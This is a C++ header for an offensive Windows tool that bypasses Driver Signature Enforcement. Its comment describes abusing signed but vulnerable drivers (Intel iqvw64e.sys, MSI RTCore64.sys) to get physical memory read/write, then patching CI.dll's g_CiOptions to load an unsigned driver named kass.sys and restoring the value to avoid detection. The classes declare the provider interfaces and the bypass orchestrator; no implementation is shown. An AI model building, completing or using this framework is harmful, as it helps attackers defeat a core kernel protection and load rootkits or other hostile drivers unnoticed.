#pragma once

#include <windows.h>
#include <string>

/*
 * DSE (Driver Signature Enforcement) bypass framework.
 *
 * Uses a legitimately signed but vulnerable driver to obtain a physical
 * memory read/write primitive, then patches CI.dll's g_CiOptions to
 * allow unsigned drivers to load — no test signing watermark needed.
 *
 * The user must supply their own copy of the vulnerable driver. This
 * framework supports multiple known vulnerable drivers via a plugin
 * interface (IPhysMemProvider).
 *
 * Supported drivers (user must obtain the .sys themselves):
 *   - iqvw64e.sys  (Intel Network Adapter Diagnostic Driver)
 *   - RTCore64.sys  (MSI Afterburner)
 *
 * Flow:
 *   1. Load vulnerable driver via SCM
 *   2. Use its physical memory R/W to find ntoskrnl in memory
 *   3. Scan ntoskrnl for CI.dll!g_CiOptions reference
 *   4. Patch g_CiOptions to 0 (disable enforcement)
 *   5. Load our unsigned driver (kass.sys)
 *   6. Restore g_CiOptions to original value
 *   7. Unload vulnerable driver
 *
 * Result: Our driver is loaded, DSE is re-enabled, no test signing
 * watermark, no unsigned driver flag on our image.
 */

namespace kass {
namespace dse {

/* Physical memory read/write abstraction */
class IPhysMemProvider {
public:
    virtual ~IPhysMemProvider() = default;
    virtual bool Open() = 0;
    virtual void Close() = 0;
    virtual bool ReadPhysical(ULONG64 address, void* buffer, ULONG size) = 0;
    virtual bool WritePhysical(ULONG64 address, const void* buffer, ULONG size) = 0;
    virtual bool ReadVirtual(ULONG64 address, void* buffer, ULONG size) = 0;
    virtual bool WriteVirtual(ULONG64 address, const void* buffer, ULONG size) = 0;
};

/* Intel iqvw64e.sys provider */
class IntelProvider : public IPhysMemProvider {
public:
    bool Open() override;
    void Close() override;
    bool ReadPhysical(ULONG64 address, void* buffer, ULONG size) override;
    bool WritePhysical(ULONG64 address, const void* buffer, ULONG size) override;
    bool ReadVirtual(ULONG64 address, void* buffer, ULONG size) override;
    bool WriteVirtual(ULONG64 address, const void* buffer, ULONG size) override;

private:
    HANDLE m_hDevice = INVALID_HANDLE_VALUE;
};

/* RTCore64.sys provider */
class RTCoreProvider : public IPhysMemProvider {
public:
    bool Open() override;
    void Close() override;
    bool ReadPhysical(ULONG64 address, void* buffer, ULONG size) override;
    bool WritePhysical(ULONG64 address, const void* buffer, ULONG size) override;
    bool ReadVirtual(ULONG64 address, void* buffer, ULONG size) override;
    bool WriteVirtual(ULONG64 address, const void* buffer, ULONG size) override;

private:
    HANDLE m_hDevice = INVALID_HANDLE_VALUE;
};

/* Main DSE bypass orchestrator */
class DseBypass {
public:
    enum class ProviderType { Intel, RTCore, Auto };

    DseBypass();
    ~DseBypass();

    /* Full bypass flow: disable DSE, load driver, re-enable DSE */
    bool LoadDriverUnsigned(const std::wstring& driverPath,
                            const std::wstring& serviceName,
                            const std::wstring& vulnDriverPath,
                            ProviderType provType = ProviderType::Auto);

    /* Just disable DSE (manual mode) */
    bool DisableDse(const std::wstring& vulnDriverPath,
                    ProviderType provType = ProviderType::Auto);

    /* Restore DSE to original value */
    bool RestoreDse();

    /* Check current DSE state */
    static bool IsDseEnabled();
    static bool IsTestSigningOn();

    /* Translated memory access (uses VA->PA when needed) */
    bool TranslatedRead(ULONG64 va, void* buffer, ULONG size);
    bool TranslatedWrite(ULONG64 va, const void* buffer, ULONG size);

private:
    bool FindCiOptions();
    bool LoadVulnDriver(const std::wstring& path);
    bool UnloadVulnDriver();
    bool InitPageTableWalk();
    ULONG64 VirtToPhys(ULONG64 va);

    IPhysMemProvider* m_provider = nullptr;
    std::wstring      m_vulnServiceName;
    ULONG64           m_ciOptionsAddr = 0;
    ULONG             m_ciOptionsOriginal = 0;
    ULONG64           m_cr3 = 0;
    bool              m_patched = false;
    bool              m_usePhysicalTranslation = false;
};

} // namespace dse
} // namespace kass
